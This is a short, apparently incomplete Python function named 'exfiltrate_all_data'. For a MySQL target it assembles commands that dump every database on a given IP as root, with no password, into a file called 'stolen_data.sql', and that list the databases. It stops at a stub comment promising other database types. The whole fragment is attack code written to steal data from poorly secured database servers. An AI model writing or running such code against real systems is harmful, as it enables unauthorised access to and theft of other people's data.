def exfiltrate_all_data(ip, db_type):
    if db_type == 'mysql':
        commands = [
            f"mysqldump -h {ip} -u root --all-databases > stolen_data.sql",
            f"mysql -h {ip} -e 'SHOW DATABASES;'"
        ]
    # Add exfiltration for other database types